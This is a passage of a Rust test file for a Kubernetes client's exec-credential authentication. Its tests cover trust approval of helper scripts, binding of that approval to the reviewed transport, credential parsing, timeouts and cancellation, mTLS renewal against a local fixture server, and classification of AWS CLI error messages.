use super::*;
#[cfg(unix)]
#[path = "cloud_auth_tests.rs"]
pub(super) mod cloud_simulation;
use serde_json::json;
use std::sync::atomic::{AtomicUsize, Ordering};

static NEXT: AtomicUsize = AtomicUsize::new(0);
pub(super) struct Fixture(pub(super) PathBuf);
impl Fixture {
    pub(super) fn new() -> Self {
        let path = std::env::temp_dir().join(format!(
            "kithscope-auth-owned-{}-{}",
            std::process::id(),
            NEXT.fetch_add(1, Ordering::Relaxed)
        ));
        std::fs::create_dir(&path).unwrap();
        Self(std::fs::canonicalize(path).unwrap())
    }
    fn file(&self, name: &str, body: &str) -> PathBuf {
        let path = self.0.join(name);
        std::fs::write(&path, body).unwrap();
        path
    }
    pub(super) fn helper(&self, body: &str) -> PathBuf {
        let path = self.file("synthetic-helper", &format!("#!/bin/sh\n{body}\n"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o700)).unwrap();
        }
        path
    }
    fn config(&self, exec: serde_json::Value) -> PathBuf {
        self.file("config", &json!({"apiVersion":"v1","kind":"Config","clusters":[{"name":"test","cluster":{"server":"https://localhost:65534"}}],"users":[{"name":"test","user":{"exec":exec}}],"contexts":[{"name":"chosen","context":{"cluster":"test","user":"test"}}],"current-context":"never"}).to_string())
    }
}
impl Drop for Fixture {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}
fn exec(path: &Path, protocol: &str) -> serde_json::Value {
    json!({"apiVersion":protocol,"command":path,"interactiveMode":"Never"})
}
fn credential(protocol: &str, extra: serde_json::Value) -> String {
    json!({"apiVersion":protocol,"kind":"ExecCredential","status":extra}).to_string()
}
async fn build_provider(fixture: &Fixture, body: &str) -> Arc<ExecProvider> {
    let helper = fixture.helper(body);
    let config = fixture.config(exec(&helper, "client.authentication.k8s.io/v1"));
    provider_for(config).await
}
async fn provider_for(config: PathBuf) -> Arc<ExecProvider> {
    let trust = inspect_auth(std::slice::from_ref(&config), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    let prepared = file_work(&FILE_LOADS, move || {
        prepare(&[config], "chosen", Some(trust))
    })
    .await
    .unwrap();
    let (exec, request) = prepared.exec.unwrap();
    Arc::new(ExecProvider {
        config: prepared.config,
        exec,
        request,
        state: tokio::sync::Mutex::new(ExecState {
            clients: None,
            refresh_at: Instant::now(),
            failed_until: Instant::now(),
            generation: 0,
            error: None,
        }),
    })
}
#[tokio::test]
async fn untrusted_helpers_never_execute_and_changed_arguments_invalidate_approval() {
    let fixture = Fixture::new();
    let marker = fixture.0.join("must-not-exist");
    let helper = fixture.helper(&format!("touch '{}'", marker.display()));
    let path = fixture.config(exec(&helper, "client.authentication.k8s.io/v1"));
    let result = Connection::load(&path, "chosen", 1).await;
    assert_eq!(result.err().unwrap().kind, ErrorKind::UnsupportedAuth);
    assert!(!marker.exists());
    let trust = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    let mut changed = exec(&helper, "client.authentication.k8s.io/v1");
    changed["args"] = json!(["changed"]);
    fixture.config(changed);
    let result = Connection::load_selected(&[path], "chosen", 1, Some(trust)).await;
    assert_eq!(result.err().unwrap().kind, ErrorKind::UnsupportedAuth);
    assert!(!marker.exists());
}
#[tokio::test]
async fn approved_exec_is_bound_to_the_reviewed_transport() {
    let fixture = Fixture::new();
    let marker = fixture.0.join("ran");
    let helper = fixture.helper(&format!("touch '{}'", marker.display()));
    let path = fixture.config(exec(&helper, "client.authentication.k8s.io/v1"));
    let mut original: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&path).unwrap()).unwrap();
    let ca = fixture.file("selected-ca", "first synthetic CA");
    original["clusters"][0]["cluster"]["certificate-authority"] = json!(ca);
    std::fs::write(&path, original.to_string()).unwrap();
    let request = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap();
    assert_eq!(request.server_authority, "localhost:65534");
    let trust = request.approve();
    for (field, value) in [
        ("server", json!("https://127.0.0.1:65533")),
        ("tls-server-name", json!("changed.invalid")),
        ("insecure-skip-tls-verify", json!(true)),
        ("proxy-url", json!("http://127.0.0.1:65533")),
    ] {
        let mut changed = original.clone();
        changed["clusters"][0]["cluster"][field] = value;
        std::fs::write(&path, changed.to_string()).unwrap();
        let result = Connection::load_selected(
            std::slice::from_ref(&path),
            "chosen",
            1,
            Some(trust.clone()),
        )
        .await;
        assert_eq!(
            result.err().unwrap().kind,
            ErrorKind::UnsupportedAuth,
            "{field}"
        );
    }
    std::fs::write(&path, original.to_string()).unwrap();
    std::fs::write(ca, "different synthetic CA at the same path").unwrap();
    let result = Connection::load_selected(
        std::slice::from_ref(&path),
        "chosen",
        1,
        Some(trust.clone()),
    )
    .await;
    assert_eq!(result.err().unwrap().kind, ErrorKind::UnsupportedAuth);
    original["users"][0]["user"] = json!({"token": "unreviewed-fixture"});
    std::fs::write(&path, original.to_string()).unwrap();
    let result = Connection::load_selected(&[path], "chosen", 1, Some(trust)).await;
    assert_eq!(result.err().unwrap().kind, ErrorKind::UnsupportedAuth);
    assert!(!marker.exists());
}

#[tokio::test]
async fn v1_and_beta_protocols_expiry_and_sanitized_failures() {
    for protocol in [
        "client.authentication.k8s.io/v1",
        "client.authentication.k8s.io/v1beta1",
    ] {
        let fixture = Fixture::new();
        let output = credential(
            protocol,
            json!({"token":"fixture-secret", "expirationTimestamp":"2099-01-01T00:00:00Z"}),
        );
        let helper = fixture.helper(&format!("printf '%s' '{output}'"));
        let path = fixture.config(exec(&helper, protocol));
        let request = inspect_auth(std::slice::from_ref(&path), "chosen")
            .await
            .unwrap()
            .unwrap();
        let selected = selected(&[path], "chosen").unwrap();
        let config = exec_config(&selected.kubeconfig, "chosen")
            .unwrap()
            .unwrap();
        let output = execute(&config, &request, None).await.unwrap();
        let base = Config::new("https://localhost".parse().unwrap());
        let (config, expiry) = parse_credential(&base, protocol, &output).unwrap();
        assert!(config.auth_info.token.is_some());
        assert!(expiry > Instant::now());
        let expired = credential(
            protocol,
            json!({"token":"fixture-secret", "expirationTimestamp":"2000-01-01T00:00:00Z"}),
        );
        assert_eq!(
            parse_credential(&base, protocol, expired.as_bytes())
                .err()
                .unwrap()
                .kind,
            ErrorKind::Authentication
        );
        let wrong = credential(
            "client.authentication.k8s.io/v0",
            json!({"token":"fixture-secret"}),
        );
        assert!(
            !parse_credential(&base, protocol, wrong.as_bytes())
                .err()
                .unwrap()
                .message
                .contains("fixture-secret")
        );
    }
}
#[tokio::test]
async fn shared_refresh_runs_one_helper_and_explicit_renewal_updates_both_clients() {
    let fixture = Fixture::new();
    let count = fixture.0.join("count");
    let output = credential(
        "client.authentication.k8s.io/v1",
        json!({"token":"fixture-secret"}),
    );
    let provider = build_provider(
        &fixture,
        &format!("printf x >> '{}'\nprintf '%s' '{output}'", count.display()),
    )
    .await;
    let a = provider.clone();
    let b = provider.clone();
    let (a, b) = tokio::join!(a.refresh(false, None), b.refresh(false, None));
    assert_eq!(a.unwrap().generation, b.unwrap().generation);
    assert_eq!(std::fs::read(&count).unwrap(), b"x");
    AuthSession(provider.clone()).renew().await.unwrap();
    assert_eq!(std::fs::read(&count).unwrap(), b"xx");
    assert_eq!(
        AuthSession(provider.clone()).state().await,
        RenewalState::Ready
    );
    fixture.helper("exit 1");
    let error = AuthSession(provider).renew().await.err().unwrap();
    assert_eq!(error.kind, ErrorKind::UnsupportedAuth);
}
#[tokio::test]
async fn helper_output_limits_failure_cooldown_and_protocol_validation() {
    let fixture = Fixture::new();
    let provider = build_provider(&fixture, "printf 'secret-helper-error' >&2\nexit 7").await;
    let error = provider.refresh(false, None).await.err().unwrap();
    assert!(!error.message.contains("secret-helper-error"));
    assert_eq!(provider.refresh(false, None).await.err().unwrap(), error);
    let fixture = Fixture::new();
    let provider = build_provider(&fixture, "dd if=/dev/zero bs=4096 count=70 2>/dev/null").await;
    assert_eq!(
        provider.refresh(false, None).await.err().unwrap().kind,
        ErrorKind::Capacity
    );
    let fixture = Fixture::new();
    let helper = fixture.helper("exit 0");
    for protocol in ["v1", "client.authentication.k8s.io/v1alpha1"] {
        let path = fixture.config(exec(&helper, protocol));
        assert_eq!(
            inspect_auth(&[path], "chosen").await.err().unwrap().kind,
            ErrorKind::UnsupportedAuth
        );
    }
}
#[tokio::test]
async fn interactive_auth_is_intentional_and_reports_stdin_truthfully() {
    let fixture = Fixture::new();
    let body = "case \"$KUBERNETES_EXEC_INFO\" in *'\"interactive\":true'*) ;; *) exit 9;; esac\nprintf 'Enter code: ' >&2\nread code\n[ \"$code\" = 123456 ] || exit 8\nprintf '%s' '{\"apiVersion\":\"client.authentication.k8s.io/v1\",\"kind\":\"ExecCredential\",\"status\":{\"token\":\"interactive-fixture\"}}'";
    let helper = fixture.helper(body);
    let mut config = exec(&helper, "client.authentication.k8s.io/v1");
    config["interactiveMode"] = json!("Always");
    let path = fixture.config(config);
    let request = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap();
    let loaded = Connection::load_selected(&[path], "chosen", 1, Some(request.approve()))
        .await
        .unwrap();
    let auth = loaded.authentication.unwrap();
    assert_eq!(
        auth.renew().await.err().unwrap().kind,
        ErrorKind::UnsupportedAuth
    );
    assert_eq!(auth.state().await, RenewalState::InteractionRequired);
    let (input, rx) = mpsc::channel(4);
    let (prompts, mut output) = mpsc::channel(4);
    let renew = tokio::spawn(async move {
        auth.renew_interactive(InteractionIo { stdin: rx, prompts })
            .await
    });
    let prompt = tokio::time::timeout(Duration::from_secs(10), output.recv())
        .await
        .unwrap()
        .unwrap();
    assert_eq!(prompt, b"Enter code: ");
    input.send(b"123456\n".to_vec()).await.unwrap();
    renew.await.unwrap().unwrap();
}
#[tokio::test]
async fn explicit_multifile_merge_preserves_source_relative_paths_and_first_wins() {
    let first = Fixture::new();
    let second = Fixture::new();
    let first_config = first.file("first",&json!({"apiVersion":"v1","kind":"Config","clusters":[{"name":"first","cluster":{"server":"https://first.invalid","certificate-authority":"ca.pem"}}],"contexts":[{"name":"same","context":{"cluster":"first"}}]}).to_string());
    let second_config = second.file("second",&json!({"apiVersion":"v1","kind":"Config","clusters":[{"name":"second","cluster":{"server":"https://second.invalid","certificate-authority":"ca.pem"}}],"contexts":[{"name":"same","context":{"cluster":"second"}},{"name":"other","context":{"cluster":"second"}}]}).to_string());
    let selected = selected(&[first_config, second_config], "same").unwrap();
    assert_eq!(
        selected.kubeconfig.contexts[0]
            .context
            .as_ref()
            .unwrap()
            .cluster,
        "first"
    );
    assert_eq!(
        selected.kubeconfig.clusters[0]
            .cluster
            .as_ref()
            .unwrap()
            .certificate_authority,
        Some(first.0.join("ca.pem").display().to_string())
    );
    assert_eq!(
        selected.kubeconfig.clusters[1]
            .cluster
            .as_ref()
            .unwrap()
            .certificate_authority,
        Some(second.0.join("ca.pem").display().to_string())
    );
    assert_eq!(selected.kubeconfig.contexts.len(), 2);
    let helper = first.helper("exit 0");
    let _ = helper;
    let config = first.config(exec(
        Path::new("./synthetic-helper"),
        "client.authentication.k8s.io/v1",
    ));
    assert_eq!(
        inspect_auth(&[config], "chosen")
            .await
            .unwrap()
            .unwrap()
            .executable,
        first.0.join("synthetic-helper")
    );
}
#[cfg(unix)]
#[tokio::test]
async fn cancelling_auth_terminates_its_helper_process_group_and_releases_refresh() {
    let fixture = Fixture::new();
    let pidfile = fixture.0.join("pid");
    let provider = build_provider(
        &fixture,
        &format!("echo $$ > '{}'\nexec sleep 30", pidfile.display()),
    )
    .await;
    let mut task = tokio::spawn({
        let provider = provider.clone();
        async move { provider.refresh(false, None).await }
    });
    // Shared admission is bounded by the real provider, independently of this
    // test's cancellation assertion. Await startup or its actual failure.
    tokio::select! {
        result=&mut task=>panic!("Credential refresh completed before helper startup: {:?}",result.unwrap().err().map(|error|error.kind)),
        _=async {while !pidfile.exists(){tokio::time::sleep(Duration::from_millis(10)).await;}}=>{}
    }
    let pid: i32 = std::fs::read_to_string(&pidfile)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    task.abort();
    let _ = task.await;
    tokio::time::timeout(Duration::from_secs(3), async {
        loop {
            if unsafe { libc::kill(pid, 0) } == -1 {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .unwrap();
    assert!(
        tokio::time::timeout(Duration::from_secs(1), provider.state.lock())
            .await
            .is_ok()
    );
}
#[tokio::test]
async fn certificate_protocol_requires_both_halves_and_validates_expiry_and_token_headers() {
    let base = Config::new("https://localhost".parse().unwrap());
    for status in [
        json!({}),
        json!({"clientCertificateData":"cert"}),
        json!({"clientKeyData":"key"}),
        json!({"token":"line\nbreak"}),
        json!({"token":""}),
        json!({"token":"x","expirationTimestamp":"not-a-time"}),
    ] {
        let output = credential("client.authentication.k8s.io/v1", status);
        assert!(
            parse_credential(&base, "client.authentication.k8s.io/v1", output.as_bytes()).is_err()
        );
    }
    let output = credential(
        "client.authentication.k8s.io/v1",
        json!({"clientCertificateData":"cert","clientKeyData":"key"}),
    );
    let (config, _) =
        parse_credential(&base, "client.authentication.k8s.io/v1", output.as_bytes()).unwrap();
    assert!(config.auth_info.client_certificate_data.is_some());
    assert!(configured_client(config, false, None).is_err()); // TLS parser rejects malformed synthetic PEM.
}

#[tokio::test]
async fn actual_http_transport_uses_refreshed_header_and_never_replays_rejected_write() {
    use tokio::net::TcpListener;
    let fixture = Fixture::new();
    let count = fixture.0.join("count");
    let output = credential(
        "client.authentication.k8s.io/v1",
        json!({"token":"transport-fixture"}),
    );
    let mut provider = build_provider(
        &fixture,
        &format!("printf x >> '{}'\nprintf '%s' '{output}'", count.display()),
    )
    .await;
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    // Private fixture transport only; public configuration still requires HTTPS.
    Arc::get_mut(&mut provider).unwrap().config.cluster_url =
        format!("http://{addr}").parse().unwrap();
    let (seen, mut received) = mpsc::channel(4);
    let server = tokio::spawn(async move {
        for status in ["200 OK", "401 Unauthorized", "200 OK"] {
            let (mut stream, _) = listener.accept().await.unwrap();
            let mut request = Vec::new();
            loop {
                let mut buffer = [0; 1024];
                let n = stream.read(&mut buffer).await.unwrap();
                request.extend_from_slice(&buffer[..n]);
                if request.windows(4).any(|part| part == b"\r\n\r\n") {
                    break;
                }
            }
            seen.send(String::from_utf8(request).unwrap())
                .await
                .unwrap();
            stream
                .write_all(
                    format!(
                        "HTTP/1.1 {status}\r\nContent-Length: 2\r\nConnection: close\r\n\r\n{{}}"
                    )
                    .as_bytes(),
                )
                .await
                .unwrap();
        }
    });
    let client = provider.client(false);
    let request = || {
        http::Request::builder()
            .method("PATCH")
            .uri("/synthetic-resource")
            .body(kube::client::Body::empty())
            .unwrap()
    };
    assert_eq!(client.send(request()).await.unwrap().status(), 200);
    assert!(
        received
            .recv()
            .await
            .unwrap()
            .contains("authorization: Bearer transport-fixture")
    );
    assert_eq!(client.send(request()).await.unwrap().status(), 401);
    assert!(received.recv().await.unwrap().starts_with("PATCH "));
    // Rejected request was issued once, and ordinary background callers do not start a prompt storm.
    assert!(client.send(request()).await.is_err());
    assert!(received.try_recv().is_err());
    assert_eq!(std::fs::read(&count).unwrap(), b"x");
    AuthSession(provider).renew().await.unwrap();
    assert_eq!(client.send(request()).await.unwrap().status(), 200);
    assert!(
        received
            .recv()
            .await
            .unwrap()
            .contains("authorization: Bearer transport-fixture")
    );
    assert_eq!(std::fs::read(&count).unwrap(), b"xx");
    server.await.unwrap();
}

#[tokio::test]
async fn request_boundary_preserves_helper_authentication_and_interaction_errors() {
    for (body, mode, expected) in [
        ("exit 7", "Never", ErrorKind::Authentication),
        ("exit 0", "Always", ErrorKind::UnsupportedAuth),
    ] {
        let fixture = Fixture::new();
        let helper = fixture.helper(body);
        let mut exec = exec(&helper, "client.authentication.k8s.io/v1");
        exec["interactiveMode"] = json!(mode);
        let config = fixture.config(exec);
        let trust = inspect_auth(std::slice::from_ref(&config), "chosen")
            .await
            .unwrap()
            .unwrap()
            .approve();
        let loaded = Connection::load_selected(&[config], "chosen", 3, Some(trust))
            .await
            .unwrap();
        let result = loaded.connection.namespaces(4).await;
        assert_eq!(result.error.unwrap().kind, expected);
    }
}

#[tokio::test]
async fn actual_mtls_exec_certificate_renewal_rebuilds_identity_and_token_clears_static_certificate()
 {
    let fixture = Fixture::new();
    let script = Path::new(env!("CARGO_MANIFEST_DIR")).join("../../test-api/auth_tls_fixture.py");
    let mut server = tokio::process::Command::new("python3")
        .arg(script)
        .arg(&fixture.0)
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .kill_on_drop(true)
        .spawn()
        .unwrap();
    let ready = fixture.0.join("ready.json");
    tokio::time::timeout(Duration::from_secs(20), async {
        while !ready.exists() {
            assert!(
                server.try_wait().unwrap().is_none(),
                "owned TLS fixture exited during certificate setup"
            );
            tokio::time::sleep(Duration::from_millis(20)).await;
        }
    })
    .await
    .unwrap();
    let endpoint: serde_json::Value =
        serde_json::from_slice(&std::fs::read(&ready).unwrap()).unwrap();
    let output = fixture.0.join("credentials.json");
    std::fs::copy(fixture.0.join("helper-one.json"), &output).unwrap();
    let helper = fixture.helper(&format!("exec /bin/cat '{}'", output.display()));
    let mut config: serde_json::Value = serde_json::from_str(
        &std::fs::read_to_string(fixture.config(exec(&helper, "client.authentication.k8s.io/v1")))
            .unwrap(),
    )
    .unwrap();
    config["clusters"][0]["cluster"]["server"] = endpoint["endpoint"].clone();
    config["clusters"][0]["cluster"]["certificate-authority"] = json!(fixture.0.join("ca.crt"));
    config["users"][0]["user"]["client-certificate"] = json!(fixture.0.join("helper-one.crt"));
    config["users"][0]["user"]["client-key"] = json!(fixture.0.join("helper-one.key"));
    let path = fixture.file("config", &config.to_string());
    let trust = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    let loaded = Connection::load_selected(&[path], "chosen", 1, Some(trust))
        .await
        .unwrap();
    assert_eq!(loaded.connection.namespaces(1).await.error, None);
    std::fs::copy(fixture.0.join("helper-two.json"), &output).unwrap();
    loaded
        .authentication
        .as_ref()
        .unwrap()
        .renew()
        .await
        .unwrap();
    assert_eq!(loaded.connection.namespaces(2).await.error, None);
    let peers = std::fs::read_to_string(fixture.0.join("peers.jsonl")).unwrap();
    let names: Vec<_> = peers
        .lines()
        .map(|line| {
            serde_json::from_str::<serde_json::Value>(line).unwrap()["cn"]
                .as_str()
                .unwrap()
                .to_string()
        })
        .collect();
    assert_eq!(names, vec!["helper-one", "helper-two"]);
    std::fs::write(
        &output,
        credential(
            "client.authentication.k8s.io/v1",
            json!({"token":"token-only-fixture"}),
        ),
    )
    .unwrap();
    loaded
        .authentication
        .as_ref()
        .unwrap()
        .renew()
        .await
        .unwrap();
    assert!(
        loaded.connection.namespaces(3).await.error.is_some(),
        "token-only renewal must not retain the original static client identity"
    );
    assert_eq!(
        std::fs::read_to_string(fixture.0.join("peers.jsonl"))
            .unwrap()
            .lines()
            .count(),
        2
    );
    server.kill().await.unwrap();
    let _ = server.wait().await;
}

#[tokio::test]
async fn helper_timeout_keeps_typed_error_through_real_request_boundary() {
    let fixture = Fixture::new();
    let marker = fixture.0.join("started");
    let helper = fixture.helper(&format!("touch '{}'\nexec sleep 90", marker.display()));
    let path = fixture.config(exec(&helper, "client.authentication.k8s.io/v1"));
    let trust = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    let loaded = Connection::load_selected(&[path], "chosen", 1, Some(trust))
        .await
        .unwrap();
    // Exercise the accepted real kube Client boundary directly: credential admission
    // can wait behind other tests' bounded shared slots. Starting the enclosing
    // ordinary-request 40s budget before admission would conflate that budget with
    // the helper's 30s budget this test is specifically checking.
    let client = loaded.connection.client.clone();
    let mut request = tokio::spawn(async move {
        let request = http::Request::get("/api/v1/namespaces")
            .body(kube::client::Body::empty())
            .unwrap();
        client.send(request).await.map_err(api_error)
    });
    tokio::select! {
        result=&mut request=>panic!("Authentication request completed before synthetic helper startup: {:?}",result.unwrap().err().map(|error|error.kind)),
        _=async {while !marker.exists(){tokio::time::sleep(Duration::from_millis(10)).await;}}=>{}
    }
    tokio::time::pause();
    tokio::time::advance(Duration::from_secs(31)).await;
    let error = request.await.unwrap().unwrap_err();
    assert_eq!(error.kind, ErrorKind::Timeout);
    assert!(error.message.contains("helper was terminated"));
}

#[cfg(unix)]
#[tokio::test]
async fn symlinked_selected_origins_match_kube_relative_reference_semantics_and_remain_distinct() {
    let owner = Fixture::new();
    let first = Fixture::new();
    let second = Fixture::new();
    let body = json!({"apiVersion":"v1","kind":"Config","clusters":[{"name":"test","cluster":{"server":"https://localhost:65534"}}],"users":[{"name":"test","user":{"tokenFile":"token.txt"}}],"contexts":[{"name":"chosen","context":{"cluster":"test","user":"test"}}]});
    let real = owner.file("config", &body.to_string());
    first.file("token.txt", "first-origin-token");
    second.file("token.txt", "second-origin-token");
    let a = first.0.join("chosen-config");
    let b = second.0.join("chosen-config");
    std::os::unix::fs::symlink(&real, &a).unwrap();
    std::os::unix::fs::symlink(&real, &b).unwrap();
    for path in [&a, &b] {
        let (source, ours) = read_selected_config(path).unwrap();
        assert_eq!(&source, path);
        let library = Kubeconfig::read_from(path).unwrap();
        assert_eq!(
            serde_json::to_value(ours).unwrap(),
            serde_json::to_value(library).unwrap()
        );
    }
    let left = Connection::load(&a, "chosen", 1).await.unwrap();
    let right = Connection::load(&b, "chosen", 1).await.unwrap();
    assert_ne!(left.id, right.id);
    let paths = vec![a, b];
    let selected = selected(&paths, "chosen").unwrap();
    assert_eq!(
        selected.kubeconfig.auth_infos[0]
            .auth_info
            .as_ref()
            .unwrap()
            .token_file
            .as_deref(),
        Some(first.0.join("token.txt").to_str().unwrap())
    );
}

#[tokio::test]
async fn unchanged_exec_environment_has_canonical_trust_across_independent_config_parses() {
    let fixture = Fixture::new();
    let helper = fixture.helper("exit 0");
    let mut exec = exec(&helper, "client.authentication.k8s.io/v1");
    exec["env"] = json!([{"name":"FIRST","value":"one"},{"name":"SECOND","value":"two"},{"name":"THIRD","value":"three"}]);
    exec["futureExtension"] = json!({"nested":{"z":1,"a":[{"d":2,"b":3}]}});
    let path = fixture.config(exec);
    let trust = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    for epoch in 0..16 {
        let loaded = Connection::load_selected(
            std::slice::from_ref(&path),
            "chosen",
            epoch,
            Some(trust.clone()),
        )
        .await;
        assert!(
            loaded.is_ok(),
            "unchanged environment must not invalidate approval across randomized HashMap parses"
        );
    }
}

#[cfg(unix)]
#[tokio::test]
async fn cancelling_actual_connection_request_kills_helper_and_releases_shared_refresh() {
    let fixture = Fixture::new();
    let marker = fixture.0.join("request-helper-pid");
    let helper = fixture.helper(&format!(
        "echo $$ > '{0}.tmp' && mv '{0}.tmp' '{0}'\nexec sleep 90",
        marker.display()
    ));
    let path = fixture.config(exec(&helper, "client.authentication.k8s.io/v1"));
    let trust = inspect_auth(std::slice::from_ref(&path), "chosen")
        .await
        .unwrap()
        .unwrap()
        .approve();
    let loaded = Connection::load_selected(&[path], "chosen", 1, Some(trust))
        .await
        .unwrap();
    let authentication = loaded.authentication.unwrap();
    let mut request = tokio::spawn(async move { loaded.connection.namespaces(1).await });
    // The real request has its production complete-response deadline. Wait for
    // the protocol stage, rather than racing a separate arbitrary startup timer.
    tokio::select! {
        result=&mut request=>panic!("Namespace request completed before helper startup: {:?}",result.unwrap().error.map(|error|error.kind)),
        _=async {while !marker.exists(){tokio::time::sleep(Duration::from_millis(10)).await;}}=>{}
    }
    let pid: i32 = std::fs::read_to_string(&marker)
        .unwrap()
        .trim()
        .parse()
        .unwrap();
    request.abort();
    let _ = request.await;
    tokio::time::timeout(Duration::from_secs(3),async {while unsafe{libc::kill(pid,0)}==0 {tokio::time::sleep(Duration::from_millis(10)).await;}}).await.expect("aborting the accepted Connection request must terminate its helper, not retain an auth slot until deadline");
    assert_eq!(
        tokio::time::timeout(Duration::from_secs(1), authentication.state())
            .await
            .expect("cancelled request must release coordinated refresh lock"),
        RenewalState::Expired
    );
}

fn aws_helper(fixture: &Fixture, body: &str) -> PathBuf {
    std::fs::create_dir_all(fixture.0.join("bin")).unwrap();
    let path = fixture.file("bin/aws", &format!("#!/bin/sh\n{body}\n"));
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o700)).unwrap();
    }
    path
}
fn aws_exec(path: &Path, args: &[&str], env: serde_json::Value) -> serde_json::Value {
    json!({"apiVersion":"client.authentication.k8s.io/v1beta1","command":path,"args":args,"env":env})
}

#[cfg(target_os = "macos")]
#[tokio::test]
async fn aws_exec_finds_the_runtime_beside_the_staged_launcher() {
    use std::os::unix::fs::PermissionsExt;

    let fixture = Fixture::new();
    // The official macOS installer keeps these files side by side, even in a
    // custom install directory.
    fixture.file("Python", "fixture-token");
    let launcher = fixture.file(
        "aws",
        r#"#!/bin/sh
set -e
token=$(cat "${0%/*}/Python")
printf '{"apiVersion":"client.authentication.k8s.io/v1beta1","kind":"ExecCredential","status":{"token":"%s"}}' "$token"
"#,
    );
    std::fs::set_permissions(&launcher, std::fs::Permissions::from_mode(0o700)).unwrap();
    let args = ["eks", "get-token", "--cluster-name", "fixture"];
    let provider = provider_for(fixture.config(aws_exec(&launcher, &args, json!([])))).await;
    let output = execute(&provider.exec, &provider.request, None)
        .await
        .unwrap();
    let credential: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(credential["status"]["token"], "fixture-token");
}

fn aws(kind: FailureKind) -> ProviderFailure {
    ProviderFailure::new(Provider::Aws, kind)
}
const SSO_EXPIRED: &str =
    "Error when retrieving token from sso: Token has expired and refresh failed";

/// Error output of AWS CLI 2.37 (`aws eks get-token`, `aws sts
/// get-caller-identity`, `aws sso login`) for each failure.
const AWS_OUTPUT: [(&str, FailureKind); 14] = [
    (SSO_EXPIRED, FailureKind::SsoExpired),
    (
        "aws: [ERROR]: The SSO session associated with this profile has expired or is otherwise invalid. To refresh this SSO session run aws sso login with the corresponding profile.",
        FailureKind::SsoExpired,
    ),
    (
        "Error loading SSO Token: Token for my-sso does not exist",
        FailureKind::SsoExpired,
    ),
    (
        "aws: [ERROR]: Your session has expired. Please reauthenticate using 'aws login'.",
        FailureKind::LoginExpired,
    ),
    (
        "aws: [ERROR]: An error occurred (NoCredentials): Unable to locate credentials. You can configure credentials by running \"aws login\".",
        FailureKind::NoCredentials,
    ),
    (
        "aws: [ERROR]: The config profile (dev) could not be found",
        FailureKind::ProfileMissing,
    ),
    (
        "getpass.py:99: GetPassWarning: Can not control echo on the terminal.\nWarning: Password input may be echoed.\nEnter MFA code for arn:aws:iam::111111111111:mfa/u: ",
        FailureKind::MfaRequired,
    ),
    (
        "aws: [ERROR]: Error when retrieving credentials from custom-process: ",
        FailureKind::ProcessFailed,
    ),
    (
        "aws: [ERROR]: An error occurred (ExpiredToken) when calling the GetCallerIdentity operation: The security token included in the request is expired",
        FailureKind::CredentialsExpired,
    ),
    (
        "aws: [ERROR]: An error occurred (InvalidClientTokenId) when calling the GetCallerIdentity operation: The security token included in the request is invalid.",
        FailureKind::CredentialsInvalid,
    ),
    (
        "aws: [ERROR]: SSL validation failed for https://sts.amazonaws.com/ [SSL: CERTIFICATE_VERIFY_FAILED] certificate verify failed",
        FailureKind::Tls,
    ),
    (
        "aws: [ERROR]: Could not connect to the endpoint URL: \"https://oidc.ap-southeast-1.amazonaws.com/client/register\"",
        FailureKind::Unreachable,
    ),
    (
        "Connect timeout on endpoint URL: \"https://sts.amazonaws.com/\"",
        FailureKind::Unreachable,
    ),
    (
        "aws: [ERROR]: Read timeout on endpoint URL: \"https://sts.amazonaws.com/\"",
        FailureKind::Unreachable,
    ),
];

#[test]
fn aws_failures_are_classified_only_for_aws_eks_get_token() {
    let aws_cli = Path::new("/opt/homebrew/bin/aws");
    let get_token: Vec<String> = ["eks", "get-token", "--cluster-name", "prod"]
        .map(String::from)
        .into();
    for (output, failure) in AWS_OUTPUT {
        assert_eq!(
            ProviderFailure::diagnose(aws_cli, &get_token, output),
            Some(aws(failure)),
            "{output}"
        );
    }
    assert_eq!(
        ProviderFailure::diagnose(aws_cli, &get_token, "exit status 1"),
        None
    );
    assert_eq!(
        ProviderFailure::diagnose(Path::new("/usr/bin/kubelogin"), &get_token, SSO_EXPIRED),
        None
    );
    assert_eq!(
        ProviderFailure::diagnose(
            aws_cli,
            &["sts".into(), "get-caller-identity".into()],
            SSO_EXPIRED
        ),
        None
    );
}

#[test]
fn a_provider_failure_survives_a_request_prefix_and_names_its_subject() {
    for failure in providers::PROVIDERS
        .iter()
        .flat_map(|p| providers::KINDS.map(|k| ProviderFailure::new(*p, k)))
    {
        for profile in [Some("profile dev"), Some("context ops"), None] {
            let message = failure.message(profile);
            for text in [
                message.clone(),
                format!("Cannot list /api/v1/pods. {message}"),
            ] {
                assert_eq!(
                    ProviderFailure::for_failure(&err(ErrorKind::Authentication, &text)),
                    Some(failure),
                    "{text}"
                );
            }
            assert_eq!(
                ProviderFailure::for_failure(&err(ErrorKind::Configuration, &message)),
                None
            );
        }
    }
    assert_eq!(
        aws(FailureKind::SsoExpired).message(Some("profile cag_uat")),
        "AWS profile cag_uat: SSO session expired."
    );
    assert_eq!(
        aws(FailureKind::Rejected).message(None),
        "AWS: EKS rejected the token."
    );
    assert_eq!(
        ProviderFailure::new(Provider::Google, FailureKind::Unreachable).message(None),
        "Google Cloud: Cannot reach Google Cloud."
    );
    // A subject named like a provider stays the message's provider's.
